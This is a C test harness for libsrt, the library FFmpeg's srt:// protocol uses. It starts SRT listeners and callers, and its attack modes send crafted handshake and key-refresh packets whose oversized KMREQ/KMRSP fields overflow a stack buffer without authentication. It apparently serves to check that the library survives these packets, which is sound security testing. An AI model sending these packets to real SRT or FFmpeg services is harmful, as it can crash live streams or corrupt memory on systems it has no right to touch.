/*
 * Drive the same libsrt calls FFmpeg's srt:// protocol makes
 * (srt_startup, srt_listen/srt_accept, srt_connect) and deliver the
 * control packets those calls read from the network.
 *
 * A listener must stay alive after an unauthenticated handshake that
 * carries an oversized KMREQ extension. A caller must stay alive after
 * the peer answers with an oversized KMRSP. An established socket must
 * stay alive when that same peer sends an oversized KMREQ as a
 * user-defined control packet (key refresh). No passphrase is set.
 *
 * The process exits 0 when it survives. A crash, including an
 * AddressSanitizer abort, is a failure of that property.
 *
 * Rendezvous mode is not given its own packet sequence. It reaches the
 * same handshake interpreter and the same KMREQ/KMRSP handlers these
 * cases already drive.
 */
#include <arpa/inet.h>
#include <errno.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <unistd.h>

#include "srt.h"

#define HS_VERSION_SRT1 5
#define HS_EXT_HSREQ 1
#define HS_EXT_KMREQ 2
#define SRT_CMD_HSREQ 1
#define SRT_CMD_KMREQ 3
#define SRT_CMD_KMRSP 4
#define URQ_INDUCTION 1
#define URQ_CONCLUSION (-1)
#define SRT_HS_VERSION_1_3_0 0x010300
/* Larger than the 26-word stack buffer SRTDATA_MAXSIZE (104 bytes). */
#define OVERSIZE_WORDS 80
#define HDR_WORDS 4
#define HS_WORDS 12

static void die_srt(const char *what)
{
    fprintf(stderr, "%s: %s\n", what, srt_getlasterror_str());
    exit(2);
}

static void put_u32(unsigned char *p, uint32_t v)
{
    p[0] = (unsigned char)((v >> 24) & 0xff);
    p[1] = (unsigned char)((v >> 16) & 0xff);
    p[2] = (unsigned char)((v >> 8) & 0xff);
    p[3] = (unsigned char)(v & 0xff);
}

static uint32_t get_u32(const unsigned char *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

static int udp_bind(const char *host, int port)
{
    int fd = socket(AF_INET, SOCK_DGRAM, 0);
    struct sockaddr_in addr;
    struct timeval tv;

    if (fd < 0) {
        perror("socket");
        exit(2);
    }
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons((unsigned short)port);
    if (inet_pton(AF_INET, host, &addr.sin_addr) != 1) {
        fprintf(stderr, "bad address %s\n", host);
        exit(2);
    }
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("bind");
        exit(2);
    }
    tv.tv_sec = 3;
    tv.tv_usec = 0;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    return fd;
}

static int udp_port(int fd)
{
    struct sockaddr_in addr;
    socklen_t len = sizeof(addr);
    if (getsockname(fd, (struct sockaddr *)&addr, &len) < 0) {
        perror("getsockname");
        exit(2);
    }
    return ntohs(addr.sin_port);
}

static void write_handshake(unsigned char *hs, int version, int type, int req,
                            uint32_t cookie, uint32_t id)
{
    int i;
    for (i = 0; i < HS_WORDS; i++)
        put_u32(hs + 4 * i, 0);
    put_u32(hs + 0, (uint32_t)version);
    put_u32(hs + 4, (uint32_t)type);
    put_u32(hs + 8, 1000);             /* ISN */
    put_u32(hs + 12, 1500);            /* MSS */
    put_u32(hs + 16, 256);             /* flight flag size */
    put_u32(hs + 20, (uint32_t)req);
    put_u32(hs + 24, id);
    put_u32(hs + 28, cookie);
}

static size_t write_header(unsigned char *pkt, uint32_t word0, uint32_t dest_id)
{
    put_u32(pkt + 0, word0);
    put_u32(pkt + 4, 0);
    put_u32(pkt + 8, 1);
    put_u32(pkt + 12, dest_id);
    return HDR_WORDS * 4;
}

/* Handshake control packet. word0 0x80000000 is UMSG_HANDSHAKE. */
static size_t build_handshake_packet(unsigned char *pkt, size_t cap,
                                     uint32_t dest_id, int version, int type,
                                     int req, uint32_t cookie, uint32_t id,
                                     int cmd, int nwords)
{
    size_t off = write_header(pkt, 0x80000000u, dest_id);
    unsigned char *ext;
    int i;

    if (off + HS_WORDS * 4 + (cmd ? (1 + nwords) * 4 : 0) > cap) {
        fprintf(stderr, "packet buffer too small\n");
        exit(2);
    }
    write_handshake(pkt + off, version, type, req, cookie, id);
    off += HS_WORDS * 4;
    if (!cmd)
        return off;
    ext = pkt + off;
    put_u32(ext, ((uint32_t)cmd << 16) | (uint32_t)nwords);
    off += 4;
    for (i = 0; i < nwords; i++) {
        uint32_t word = 0;
        if (cmd == SRT_CMD_HSREQ && i == 0)
            word = SRT_HS_VERSION_1_3_0;
        put_u32(pkt + off, word);
        off += 4;
    }
    return off;
}

static int recv_packet(int fd, unsigned char *buf, size_t cap, struct sockaddr_in *from)
{
    socklen_t flen = sizeof(*from);
    ssize_t n = recvfrom(fd, buf, cap, 0, (struct sockaddr *)from, &flen);
    if (n < 0) {
        if (errno == EAGAIN || errno == EWOULDBLOCK)
            return 0;
        perror("recvfrom");
        exit(2);
    }
    return (int)n;
}

static void send_packet(int fd, const struct sockaddr_in *to, const unsigned char *pkt, size_t len)
{
    if (sendto(fd, pkt, len, 0, (const struct sockaddr *)to, sizeof(*to)) < 0) {
        perror("sendto");
        exit(2);
    }
}

static struct sockaddr_in target_addr(const char *host, int port)
{
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons((unsigned short)port);
    if (inet_pton(AF_INET, host, &addr.sin_addr) != 1) {
        fprintf(stderr, "bad address %s\n", host);
        exit(2);
    }
    return addr;
}

static SRTSOCKET new_socket(void)
{
    SRTSOCKET ss;
    int msgapi = 1;
    int yes = 1;

    if (srt_startup() < 0)
        die_srt("srt_startup");
    ss = srt_create_socket();
    if (ss == SRT_INVALID_SOCK)
        die_srt("srt_create_socket");
    /* FFmpeg leaves message API at the library default, which is on. */
    if (srt_setsockopt(ss, 0, SRTO_MESSAGEAPI, &msgapi, sizeof(msgapi)) < 0)
        die_srt("SRTO_MESSAGEAPI");
    if (srt_setsockopt(ss, 0, SRTO_RCVSYN, &yes, sizeof(yes)) < 0)
        die_srt("SRTO_RCVSYN");
    return ss;
}

static void listener_main(const char *host, int port, int enforced)
{
    SRTSOCKET ss = new_socket();
    struct sockaddr_in addr = target_addr(host, port);
    struct sockaddr_in peer;
    int peerlen = sizeof(peer);
    SRTSOCKET acc;
    int timeout_ms = 4000;

    /* FFmpeg forwards enforced_encryption=0 as SRTO_ENFORCEDENCRYPTION.
       The library default is on, which rejects a KMREQ before the copy.
       Turning it off is a supported srt:// option and still has no passphrase. */
    if (enforced >= 0) {
        if (srt_setsockopt(ss, 0, SRTO_ENFORCEDENCRYPTION, &enforced, sizeof(enforced)) < 0)
            die_srt("SRTO_ENFORCEDENCRYPTION");
    }

    if (srt_setsockopt(ss, 0, SRTO_RCVTIMEO, &timeout_ms, sizeof(timeout_ms)) < 0)
        die_srt("SRTO_RCVTIMEO");
    if (srt_bind(ss, (struct sockaddr *)&addr, sizeof(addr)) < 0)
        die_srt("srt_bind");
    if (srt_listen(ss, 1) < 0)
        die_srt("srt_listen");
    if (port == 0) {
        struct sockaddr_in bound;
        int blen = sizeof(bound);
        if (srt_getsockname(ss, (struct sockaddr *)&bound, &blen) < 0)
            die_srt("srt_getsockname");
        port = ntohs(bound.sin_port);
    }
    printf("READY %d\n", port);
    fflush(stdout);
    acc = srt_accept(ss, (struct sockaddr *)&peer, &peerlen);
    if (acc == SRT_INVALID_SOCK) {
        /* Rejecting the handshake is fine. Dying is not. */
        printf("ACCEPT_REJECTED\n");
        fflush(stdout);
        srt_close(ss);
        srt_cleanup();
        return;
    }
    printf("ACCEPTED %d\n", (int)acc);
    fflush(stdout);
    /* Stay up long enough for a follow-up control packet on this socket. */
    sleep(2);
    srt_close(acc);
    srt_close(ss);
    srt_cleanup();
}

static void caller_main(const char *host, int port, int enforced)
{
    SRTSOCKET ss = new_socket();
    struct sockaddr_in addr = target_addr(host, port);
    int conntimeo = 3000;

    if (enforced >= 0) {
        if (srt_setsockopt(ss, 0, SRTO_ENFORCEDENCRYPTION, &enforced, sizeof(enforced)) < 0)
            die_srt("SRTO_ENFORCEDENCRYPTION");
    }

    if (srt_setsockopt(ss, 0, SRTO_CONNTIMEO, &conntimeo, sizeof(conntimeo)) < 0)
        die_srt("SRTO_CONNTIMEO");
    printf("READY %d\n", port);
    fflush(stdout);
    if (srt_connect(ss, (struct sockaddr *)&addr, sizeof(addr)) == SRT_ERROR) {
        printf("CONNECT_REJECTED\n");
        fflush(stdout);
        srt_close(ss);
        srt_cleanup();
        return;
    }
    printf("CONNECTED\n");
    fflush(stdout);
    sleep(1);
    srt_close(ss);
    srt_cleanup();
}

/* Listener: induction, then a conclusion whose KMREQ extension does not fit
 * the stack buffer processSrtMsg_KMREQ copies into. No cookie is invented;
 * the value is the one the listener just sent. */
static void attack_listener(const char *host, int port)
{
    int fd = udp_bind("0.0.0.0", 0);
    struct sockaddr_in to = target_addr(host, port);
    unsigned char pkt[2048];
    unsigned char resp[2048];
    struct sockaddr_in from;
    int n;
    uint32_t cookie;
    size_t len;

    len = build_handshake_packet(pkt, sizeof(pkt), 0, 4, 0, URQ_INDUCTION, 0, 42, 0, 0);
    send_packet(fd, &to, pkt, len);
    n = recv_packet(fd, resp, sizeof(resp), &from);
    if (n < HDR_WORDS * 4 + HS_WORDS * 4) {
        fprintf(stderr, "listener sent no induction response (%d)\n", n);
        exit(2);
    }
    cookie = get_u32(resp + HDR_WORDS * 4 + 28);
    len = build_handshake_packet(pkt, sizeof(pkt), 0, HS_VERSION_SRT1,
                                 HS_EXT_HSREQ | HS_EXT_KMREQ, URQ_CONCLUSION,
                                 cookie, 42, SRT_CMD_HSREQ, 3);
    /* Append the oversized KMREQ after the HSREQ block. */
    {
        int i;
        unsigned char *km = pkt + len;
        if (len + 4 + OVERSIZE_WORDS * 4 > sizeof(pkt))
            exit(2);
        put_u32(km, ((uint32_t)SRT_CMD_KMREQ << 16) | OVERSIZE_WORDS);
        for (i = 0; i < OVERSIZE_WORDS; i++)
            put_u32(km + 4 + 4 * i, 0x11111111u);
        len += 4 + OVERSIZE_WORDS * 4;
    }
    send_packet(fd, &from, pkt, len);
    printf("SENT_KMREQ %zu\n", len);
    fflush(stdout);
    close(fd);
}

/* Caller: answer its induction with a conclusion that carries an oversized
 * KMRSP. Destination socket id is the id the caller put in its handshake. */
static void attack_caller(int port)
{
    int fd = udp_bind("0.0.0.0", port);
    unsigned char req[2048];
    unsigned char pkt[2048];
    struct sockaddr_in from;
    int n;
    uint32_t caller_id;
    size_t len;

    printf("READY %d\n", udp_port(fd));
    fflush(stdout);
    n = recv_packet(fd, req, sizeof(req), &from);
    if (n < HDR_WORDS * 4 + HS_WORDS * 4) {
        fprintf(stderr, "caller sent no handshake (%d)\n", n);
        exit(2);
    }
    caller_id = get_u32(req + HDR_WORDS * 4 + 24);
    len = build_handshake_packet(pkt, sizeof(pkt), caller_id, HS_VERSION_SRT1,
                                 HS_EXT_KMREQ, URQ_CONCLUSION, 0x12345678u, 99,
                                 SRT_CMD_KMRSP, OVERSIZE_WORDS);
    send_packet(fd, &from, pkt, len);
    printf("SENT_KMRSP %zu to socket %u\n", len, caller_id);
    fflush(stdout);
    /* Keep the socket up until the caller has processed the packet. */
    sleep(2);
    close(fd);
}

/* After a normal handshake, send UMSG_EXT/KMREQ with a payload bigger than
 * the stack buffer. Source address stays the address that completed the
 * handshake, which is the peer address the socket accepts packets from. */
static void attack_refresh(const char *host, int port, int cmd)
{
    int fd = udp_bind("0.0.0.0", 0);
    struct sockaddr_in to = target_addr(host, port);
    unsigned char pkt[2048];
    unsigned char resp[2048];
    struct sockaddr_in from;
    int n;
    uint32_t cookie;
    uint32_t sid;
    size_t len;
    int i;

    len = build_handshake_packet(pkt, sizeof(pkt), 0, 4, 0, URQ_INDUCTION, 0, 77, 0, 0);
    send_packet(fd, &to, pkt, len);
    n = recv_packet(fd, resp, sizeof(resp), &from);
    if (n < HDR_WORDS * 4 + HS_WORDS * 4) {
        fprintf(stderr, "refresh: no induction response (%d)\n", n);
        exit(2);
    }
    cookie = get_u32(resp + HDR_WORDS * 4 + 28);
    len = build_handshake_packet(pkt, sizeof(pkt), 0, HS_VERSION_SRT1,
                                 HS_EXT_HSREQ, URQ_CONCLUSION, cookie, 77,
                                 SRT_CMD_HSREQ, 3);
    send_packet(fd, &from, pkt, len);
    n = recv_packet(fd, resp, sizeof(resp), &from);
    if (n < HDR_WORDS * 4 + HS_WORDS * 4) {
        fprintf(stderr, "refresh: handshake did not complete (%d)\n", n);
        exit(2);
    }
    sid = get_u32(resp + HDR_WORDS * 4 + 24);
    len = write_header(pkt, 0x80000000u | (0x7FFFu << 16) | (uint32_t)cmd, sid);
    for (i = 0; i < OVERSIZE_WORDS; i++) {
        put_u32(pkt + len, 0x22222222u);
        len += 4;
    }
    send_packet(fd, &from, pkt, len);
    printf("SENT_REFRESH %zu to socket %u\n", len, sid);
    fflush(stdout);
    sleep(1);
    close(fd);
}

int main(int argc, char **argv)
{
    const char *mode;
    const char *host;
    int port;

    if (argc < 3) {
        fprintf(stderr, "usage: %s listener|caller|attack-listener|attack-refresh HOST PORT\n"
                        "       %s attack-caller PORT\n", argv[0], argv[0]);
        return 2;
    }
    mode = argv[1];
    if (strcmp(mode, "attack-caller") == 0) {
        attack_caller(atoi(argv[2]));
        return 0;
    }
    if (argc < 4) {
        fprintf(stderr, "need host and port\n");
        return 2;
    }
    host = argv[2];
    port = atoi(argv[3]);
    if (strcmp(mode, "listener") == 0)
        listener_main(host, port, -1);
    else if (strcmp(mode, "listener-open") == 0)
        listener_main(host, port, 0);
    else if (strcmp(mode, "caller") == 0)
        caller_main(host, port, -1);
    else if (strcmp(mode, "caller-open") == 0)
        caller_main(host, port, 0);
    else if (strcmp(mode, "attack-listener") == 0)
        attack_listener(host, port);
    else if (strcmp(mode, "attack-refresh") == 0)
        attack_refresh(host, port, SRT_CMD_KMREQ);
    else if (strcmp(mode, "attack-refresh-kmrsp") == 0)
        attack_refresh(host, port, SRT_CMD_KMRSP);
    else {
        fprintf(stderr, "unknown mode %s\n", mode);
        return 2;
    }
    return 0;
}
